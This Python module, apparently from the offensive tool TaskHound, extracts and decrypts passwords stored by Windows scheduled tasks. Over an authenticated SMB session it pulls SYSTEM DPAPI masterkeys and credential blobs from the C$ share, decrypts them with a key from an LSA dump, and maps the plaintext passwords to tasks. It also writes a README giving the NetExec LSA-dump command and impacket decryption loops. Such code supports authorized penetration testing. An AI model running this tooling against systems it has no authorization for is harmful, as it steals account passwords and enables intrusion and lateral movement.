"""
DPAPI Credential Looting Module

This module implements automatic discovery, extraction, and decryption of
Task Scheduler credentials using DPAPI masterkeys.
"""

import json
import os
import re
import struct
from binascii import unhexlify
from datetime import datetime
from io import BytesIO
from typing import Any

from impacket.smbconnection import SMBConnection as ImpacketSMBConnection

from ..parsers.task_xml import parse_task_xml
from ..smb.tasks import crawl_tasks, strip_task_root
from ..utils.helpers import is_guid
from ..utils.logging import debug, error, good, info, warn
from .decryptor import (
    DPAPIDecryptor,
    MasterkeyInfo,
    ScheduledTaskCredential,
    _decrypt_parsed_dpapi_blob,
    _parse_credential_blob,
)

_GUID_RE = re.compile(
    r"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}"
)


def _extract_guid(value: str | None) -> str | None:
    """Return the first GUID in ``value`` normalized to lowercase, if any."""
    if not value:
        return None
    match = _GUID_RE.search(value)
    return match.group(0).lower() if match else None


def _decode_task_xml(data: bytes | str) -> str:
    """Decode task XML bytes, honoring BOMs and the scheduler's UTF-16LE files."""
    if isinstance(data, str):
        return data
    if data.startswith((b"\xff\xfe", b"\xfe\xff")):
        return data.decode("utf-16", errors="ignore")
    if data.startswith(b"\xef\xbb\xbf"):
        return data.decode("utf-8-sig", errors="ignore")
    # BOM-less UTF-16LE: ASCII characters are followed by NUL bytes.
    if b"\x00" in data[:4]:
        return data.decode("utf-16-le", errors="ignore")
    try:
        return data.decode("utf-8")
    except UnicodeDecodeError:
        return data.decode("utf-16-le", errors="ignore")


def _usernames_match(cred_user: str, task_user: str | None) -> bool:
    """Match ``domain\\user`` or bare usernames case-insensitively."""
    if not cred_user or not task_user:
        return False
    if cred_user == task_user:
        return True
    if "\\" not in cred_user or "\\" not in task_user:
        return cred_user.split("\\")[-1] == task_user.split("\\")[-1]
    return False


def _task_guid(task_name: str, task_data: dict) -> str | None:
    """Extract a task GUID from explicit metadata or a GUID-named task entry."""
    for value in (task_data.get("guid"), task_data.get("task_guid"), task_data.get("name"), task_name):
        if isinstance(value, str):
            guid = _extract_guid(value)
            if guid:
                return guid
    return None


class CredentialLooter:
    """Orchestrates automatic credential looting for scheduled tasks"""

    def __init__(
        self,
        smb_conn: ImpacketSMBConnection,
        dpapi_userkey: str,
        task_files: list[tuple[str, bytes]] | None = None,
    ):
        """
        Initialize credential looter

        Args:
            smb_conn: Authenticated Impacket SMB connection
            dpapi_userkey: Hex-encoded SYSTEM dpapi_userkey from LSA dump
            task_files: Optional pre-fetched (rel_path, xml_bytes) task payloads
                to reuse instead of crawling the Tasks share again
        """
        self.smb_conn = smb_conn
        self.decryptor = DPAPIDecryptor(smb_conn, dpapi_userkey)
        self.tasks: dict[str, dict] = {}  # task_name -> task_info
        self.credentials: list[ScheduledTaskCredential] = []
        self._task_files = task_files

    def loot_all_credentials(
        self, task_files: list[tuple[str, bytes]] | None = None
    ) -> list[ScheduledTaskCredential]:
        """
        Complete credential looting workflow

        Args:
            task_files: Optional pre-fetched (rel_path, xml_bytes) task payloads
                to avoid crawling the Tasks share a second time

        Returns:
            List of decrypted scheduled task credentials with task associations
        """
        info("Starting DPAPI credential looting workflow...")

        # Step 1: Enumerate and parse all scheduled tasks
        info("Enumerating scheduled tasks...")
        self._enumerate_tasks(task_files if task_files is not None else self._task_files)
        good(f"Found {len(self.tasks)} scheduled tasks")

        # Step 2: Decrypt SYSTEM masterkeys
        info("Triaging SYSTEM masterkeys...")
        masterkeys = self.decryptor.triage_system_masterkeys()
        good(f"Decrypted {len(masterkeys)} SYSTEM masterkeys")

        # Step 3: Download and decrypt all credential blobs
        info("Downloading and decrypting credential blobs...")
        self._decrypt_all_credentials()
        decrypted_count = sum(1 for c in self.credentials if c.password is not None)
        protected_count = sum(1 for c in self.credentials if getattr(c, "credential_guard", False) is True)
        good(f"Decrypted {decrypted_count} credentials")
        if protected_count:
            warn(
                f"{protected_count} credential(s) are protected by Credential Guard and cannot be decrypted offline"
            )

        # Step 4: Associate credentials with tasks
        info("Associating credentials with tasks...")
        self._associate_credentials_with_tasks()

        good(f"Credential looting complete! Found {decrypted_count} decrypted credentials")
        return self.credentials

    def _enumerate_tasks(self, task_files: list[tuple[str, bytes]] | None = None) -> None:
        """Enumerate all scheduled task XML files recursively and parse them"""
        if task_files is None:
            try:
                task_files = crawl_tasks(self.smb_conn)
            except Exception as e:
                error(f"Failed to enumerate tasks: {e}")
                return

        for rel_path, xml_bytes in task_files:
            task_name = strip_task_root(rel_path)
            try:
                xml_content = _decode_task_xml(xml_bytes)
                task_info = parse_task_xml(xml_content)

                # Only track tasks that store credentials (LogonType = Password)
                if task_info.get("logon_type") == "Password":
                    runas = (task_info.get("runas") or "").lower()
                    self.tasks[task_name] = {
                        "name": task_name,
                        "runas": runas,
                        "xml": xml_content,
                        "task_info": task_info,
                    }
                    debug(f"Task '{task_name}' stores credentials for user: {runas}")

            except Exception as e:
                debug(f"Failed to process task {task_name}: {e}")

    def _decrypt_all_credentials(self) -> None:
        """Download and decrypt all credential blobs from systemprofile"""
        try:
            cred_path = DPAPIDecryptor.SYSTEM_CREDENTIALS_PATH + "\\"

            # List credential files
            files = self.smb_conn.listPath("C$", cred_path + "*")
            cred_files = [
                f.get_longname() for f in files if f.get_longname() not in [".", ".."] and f.get_filesize() < 10000
            ]

            info(f"Found {len(cred_files)} credential blobs to decrypt")

            # Decrypt each credential file
            for cred_file in cred_files:
                try:
                    # Download credential file
                    buffer = BytesIO()
                    self.smb_conn.getFile("C$", cred_path + cred_file, buffer.write)
                    cred_bytes = buffer.getvalue()

                    # Decrypt with DPAPI
                    result = self.decryptor.decrypt_credential_blob(
                        blob_bytes=cred_bytes,
                        task_name="",  # Will be filled in later during association
                        blob_path=cred_file,
                    )

                    if result and result.username:
                        self.credentials.append(result)
                        if getattr(result, "credential_guard", False) is True:
                            debug(
                                f"Credential Guard-protected credential for {result.username} from blob {cred_file}"
                            )
                        else:
                            debug(f"Decrypted credential: {result.username} from blob {cred_file}")
                    else:
                        debug(f"Failed to decrypt blob {cred_file} (no matching masterkey?)")

                except Exception as e:
                    debug(f"Error decrypting {cred_file}: {e}")

        except Exception as e:
            error(f"Failed to decrypt credentials: {e}")

    def _associate_credentials_with_tasks(self) -> None:
        """Match decrypted credentials to tasks by target GUID, then by username"""
        task_guids = {name: _task_guid(name, data) for name, data in self.tasks.items()}
        unclaimed = set(self.tasks)

        for cred in self.credentials:
            if not cred.username:
                continue

            cred_guid = _extract_guid(cred.target) or _extract_guid(cred.task_name)
            matched_name = None

            # Prefer the exact task GUID carried in the credential Target field
            if cred_guid:
                for task_name, task_guid in task_guids.items():
                    if task_guid == cred_guid:
                        matched_name = task_name
                        break

            if matched_name is None:
                cred_user = cred.username.lower()
                candidates = [
                    task_name
                    for task_name, task_data in self.tasks.items()
                    if _usernames_match(cred_user, task_data.get("runas"))
                ]
                if len(candidates) == 1:
                    matched_name = candidates[0]
                elif candidates:
                    # Several tasks share this account; prefer an unclaimed task so
                    # one credential is not attributed to every matching task.
                    matched_name = next(
                        (name for name in candidates if name in unclaimed),
                        candidates[0],
                    )

            if matched_name is not None:
                cred.task_name = matched_name
                unclaimed.discard(matched_name)
                debug(f"Matched credential {cred.username} to task {matched_name}")
            else:
                debug(
                    f"No task match found for credential {cred.username} (Task GUID: {cred_guid or cred.task_name})"
                )


class OfflineDPAPICollector:
    """Collects DPAPI files for offline decryption when no key is available"""

    def __init__(self, smb_conn: ImpacketSMBConnection, output_dir: str):
        """
        Initialize offline collector

        Args:
            smb_conn: Authenticated Impacket SMB connection
            output_dir: Directory to save collected files
        """
        self.smb_conn = smb_conn
        self.output_dir = output_dir
        self.masterkey_count = 0
        self.credential_count = 0

    def collect_all_files(self) -> dict[str, Any]:
        """
        Collect all DPAPI-related files for offline decryption

        Returns:
            Dictionary with collection statistics
        """
        info("Collecting DPAPI files for offline decryption...")

        # Create directory structure
        masterkey_dir = os.path.join(self.output_dir, "masterkeys")
        credential_dir = os.path.join(self.output_dir, "credentials")
        os.makedirs(masterkey_dir, exist_ok=True)
        os.makedirs(credential_dir, exist_ok=True)

        # Collect SYSTEM masterkeys
        info("Downloading SYSTEM masterkeys...")
        self._collect_masterkeys(masterkey_dir)

        # Collect credential blobs
        info("Downloading credential blobs...")
        self._collect_credentials(credential_dir)

        # Create README with instructions
        self._create_readme()

        # Create metadata file
        self._create_metadata()

        good(
            f"Collection complete: {self.masterkey_count} masterkeys, "
            f"{self.credential_count} credentials"
        )

        return {"masterkeys": self.masterkey_count, "credentials": self.credential_count, "output_dir": self.output_dir}

    def _collect_masterkeys(self, output_dir: str) -> None:
        """Download all SYSTEM masterkeys"""
        try:
            masterkey_path = DPAPIDecryptor.SYSTEM_MASTERKEY_PATH + "\\"
            files = self.smb_conn.listPath("C$", masterkey_path + "*")

            for file_info in files:
                filename = file_info.get_longname()

                # Skip directories and special entries
                if filename in [".", ".."] or file_info.is_directory():
                    continue

                # Check if it looks like a GUID (masterkey filename)
                if is_guid(filename):
                    try:
                        # Download masterkey
                        buffer = BytesIO()
                        self.smb_conn.getFile("C$", masterkey_path + filename, buffer.write)

                        # Save to disk
                        output_path = os.path.join(output_dir, filename)
                        with open(output_path, "wb") as f:
                            f.write(buffer.getvalue())

                        self.masterkey_count += 1
                        debug(f"Collected masterkey: {filename}")

                    except Exception as e:
                        debug(f"Failed to collect masterkey {filename}: {e}")

        except Exception as e:
            error(f"Failed to collect masterkeys: {e}")

    def _collect_credentials(self, output_dir: str) -> None:
        """Download all credential blobs"""
        try:
            cred_path = DPAPIDecryptor.SYSTEM_CREDENTIALS_PATH + "\\"
            files = self.smb_conn.listPath("C$", cred_path + "*")

            for file_info in files:
                filename = file_info.get_longname()

                # Skip directories and special entries
                if filename in [".", ".."] or file_info.is_directory():
                    continue

                # Only collect small files (credential blobs are typically < 10KB)
                if file_info.get_filesize() < 10000:
                    try:
                        # Download credential blob
                        buffer = BytesIO()
                        self.smb_conn.getFile("C$", cred_path + filename, buffer.write)

                        # Save to disk
                        output_path = os.path.join(output_dir, filename)
                        with open(output_path, "wb") as f:
                            f.write(buffer.getvalue())

                        self.credential_count += 1
                        debug(f"Collected credential blob: {filename}")

                    except Exception as e:
                        debug(f"Failed to collect credential {filename}: {e}")

        except Exception as e:
            error(f"Failed to collect credentials: {e}")

    def _create_readme(self) -> None:
        """Create README with decryption instructions"""
        readme_path = os.path.join(self.output_dir, "README.txt")
        readme_content = f"""DPAPI Files Collected for Offline Decryption
=============================================

Collection Date: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}
Files Collected:
  - {self.masterkey_count} SYSTEM masterkeys (in masterkeys/)
  - {self.credential_count} credential blobs (in credentials/)

DECRYPTION INSTRUCTIONS
========================

Step 1: Obtain the DPAPI_SYSTEM userkey
----------------------------------------
Use NetExec to dump LSA secrets from the target:

    nxc smb <target> -u <user> -p <pass> --lsa

Look for the dpapi_userkey (NOT dpapi_machinekey):

    dpapi_userkey: 0x51e43225e5b43b25d3768a2ae7f99934cb35d3ea


Step 2: Decrypt with TaskHound
-------------------------------
Run TaskHound in offline mode against this directory with the DPAPI key:

    taskhound --offline <this_directory> --dpapi-key 0x51e43225e5b43b25d3768a2ae7f99934cb35d3ea


Step 3: Or Decrypt with Impacket Directly
------------------------------------------
You can also use impacket's dpapi.py:

    # Decrypt masterkeys
    for mk in masterkeys/*; do
        python dpapi.py masterkey -file "$mk" -key <dpapi_userkey>
    done

    # Decrypt credentials
    for cred in credentials/*; do
        python dpapi.py credential -file "$cred" -mkdir masterkeys/
    done


NOTES
=====
- Masterkeys are in: masterkeys/
- Credential blobs are in: credentials/
- Each credential blob contains: username, password, and Task GUID
- See metadata.json for collection details
"""

        with open(readme_path, "w") as f:
            f.write(readme_content)

        debug(f"Created README: {readme_path}")

    def _create_metadata(self) -> None:
        """Create JSON metadata file"""
        metadata_path = os.path.join(self.output_dir, "metadata.json")
        metadata = {
            "collection_date": datetime.now().isoformat(),
            "masterkey_count": self.masterkey_count,
            "credential_count": self.credential_count,
            "masterkey_location": "C:\\" + DPAPIDecryptor.SYSTEM_MASTERKEY_PATH + "\\",
            "credential_location": "C:\\" + DPAPIDecryptor.SYSTEM_CREDENTIALS_PATH + "\\",
            "instructions": "See README.txt for decryption instructions",
        }

        with open(metadata_path, "w") as f:
            json.dump(metadata, f, indent=2)

        debug(f"Created metadata: {metadata_path}")


def loot_credentials(
    smb_conn: ImpacketSMBConnection,
    dpapi_userkey: str,
    task_files: list[tuple[str, bytes]] | None = None,
) -> list[ScheduledTaskCredential]:
    """
    Convenience function for credential looting

    Args:
        smb_conn: Authenticated SMB connection
        dpapi_userkey: DPAPI_SYSTEM userkey from LSA dump
        task_files: Optional pre-fetched (rel_path, xml_bytes) task payloads

    Returns:
        List of decrypted credentials with task associations
    """
    looter = CredentialLooter(smb_conn, dpapi_userkey, task_files=task_files)
    return looter.loot_all_credentials()


def collect_dpapi_files(smb_conn: ImpacketSMBConnection, output_dir: str) -> dict[str, Any]:
    """
    Convenience function for offline DPAPI file collection

    Args:
        smb_conn: Authenticated SMB connection
        output_dir: Directory to save collected files

    Returns:
        Dictionary with collection statistics
    """
    collector = OfflineDPAPICollector(smb_conn, output_dir)
    return collector.collect_all_files()


def decrypt_offline_dpapi_files(loot_dir: str, dpapi_userkey: str) -> list[ScheduledTaskCredential]:
    """
    Decrypt previously collected DPAPI files from disk

    Args:
        loot_dir: Directory containing collected masterkeys and credentials
        dpapi_userkey: Hex-encoded SYSTEM dpapi_userkey from LSA dump

    Returns:
        List of decrypted credentials
    """
    info(f"Decrypting DPAPI files from: {loot_dir}")

    # Check for dpapi_loot subdirectory structure
    masterkey_dir = os.path.join(loot_dir, "masterkeys")
    credential_dir = os.path.join(loot_dir, "credentials")

    if not os.path.exists(masterkey_dir):
        error(f"Masterkeys directory not found: {masterkey_dir}")
        warn("Expected directory structure: <loot_dir>/masterkeys/ and <loot_dir>/credentials/")
        return []

    if not os.path.exists(credential_dir):
        error(f"Credentials directory not found: {credential_dir}")
        warn("Expected directory structure: <loot_dir>/masterkeys/ and <loot_dir>/credentials/")
        return []

    # Parse dpapi_userkey
    if dpapi_userkey.startswith("0x"):
        dpapi_userkey = dpapi_userkey[2:]
    dpapi_key_bytes = unhexlify(dpapi_userkey)

    # Decrypt masterkeys from files
    info("Decrypting masterkeys from disk...")
    masterkeys: dict[str, MasterkeyInfo] = {}

    try:
        files = os.listdir(masterkey_dir)

        for filename in files:
            filepath = os.path.join(masterkey_dir, filename)

            # Skip non-files
            if not os.path.isfile(filepath):
                continue

            # Check if it looks like a GUID
            if is_guid(filename):
                try:
                    with open(filepath, "rb") as f:
                        mk_bytes = f.read()

                    mk_info = MasterkeyInfo(guid=filename.lower(), blob=mk_bytes)

                    if mk_info.decrypt(dpapi_key_bytes):
                        masterkeys[filename.lower()] = mk_info
                        debug(f"Decrypted masterkey: {mk_info.guid}")
                    else:
                        debug(f"Failed to decrypt masterkey {filename}")

                except Exception as e:
                    debug(f"Error processing masterkey {filename}: {e}")

    except Exception as e:
        error(f"Failed to process masterkeys: {e}")
        return []

    good(f"Decrypted {len(masterkeys)} masterkeys from disk")

    if not masterkeys:
        error("No masterkeys decrypted - cannot decrypt credentials")
        warn("Verify the dpapi_userkey is correct")
        return []

    # Decrypt credentials from files
    info("Decrypting credential blobs from disk...")
    credentials: list[ScheduledTaskCredential] = []

    try:
        cred_files = os.listdir(credential_dir)

        for filename in cred_files:
            filepath = os.path.join(credential_dir, filename)

            # Skip non-files
            if not os.path.isfile(filepath):
                continue

            try:
                with open(filepath, "rb") as f:
                    cred_bytes = f.read()

                # Decrypt credential blob
                result = _decrypt_credential_blob_offline(
                    blob_bytes=cred_bytes, blob_path=filename, masterkeys=masterkeys
                )

                if result and result.username:
                    credentials.append(result)
                    debug(f"Decrypted credential: {result.username} from {filename}")
                else:
                    debug(f"Failed to decrypt {filename} (no matching masterkey?)")

            except Exception as e:
                debug(f"Error decrypting {filename}: {e}")

    except Exception as e:
        error(f"Failed to process credentials: {e}")

    good(f"Decrypted {len(credentials)} credentials from disk")
    return credentials


def _decrypt_credential_blob_offline(
    blob_bytes: bytes, blob_path: str, masterkeys: dict[str, MasterkeyInfo]
) -> ScheduledTaskCredential | None:
    """
    Decrypt a credential blob using offline masterkeys

    Mirrors DPAPIDecryptor.decrypt_credential_blob() but resolves the masterkey from a
    pre-decrypted dict (files, not SMB). Shares the crypto core and field parsing.
    """
    from impacket.dpapi import DPAPI_BLOB, CredentialFile
    from impacket.uuid import bin_to_string

    try:
        # Try to parse as CredentialFile first; otherwise treat as a raw DPAPI blob
        try:
            cred_file = CredentialFile(blob_bytes)
            dpapi_blob_bytes = cred_file["Data"]
            debug("Parsed as CredentialFile format")
        except (KeyError, struct.error):
            dpapi_blob_bytes = blob_bytes
            debug("Treating as raw DPAPI blob")

        dpapi_blob = DPAPI_BLOB(dpapi_blob_bytes)
        masterkey_guid = bin_to_string(dpapi_blob["GuidMasterKey"]).lower()

        mk_info = masterkeys.get(masterkey_guid)
        if not mk_info:
            debug(f"Masterkey {masterkey_guid} not found for blob {blob_path}")
            return ScheduledTaskCredential(task_name="", blob_path=blob_path, target=None)

        decrypted = _decrypt_parsed_dpapi_blob(dpapi_blob, mk_info)
        if not decrypted:
            return None

        return _parse_credential_blob(decrypted, blob_path)

    except Exception as e:
        debug(f"Error decrypting credential blob: {e}")
        return None
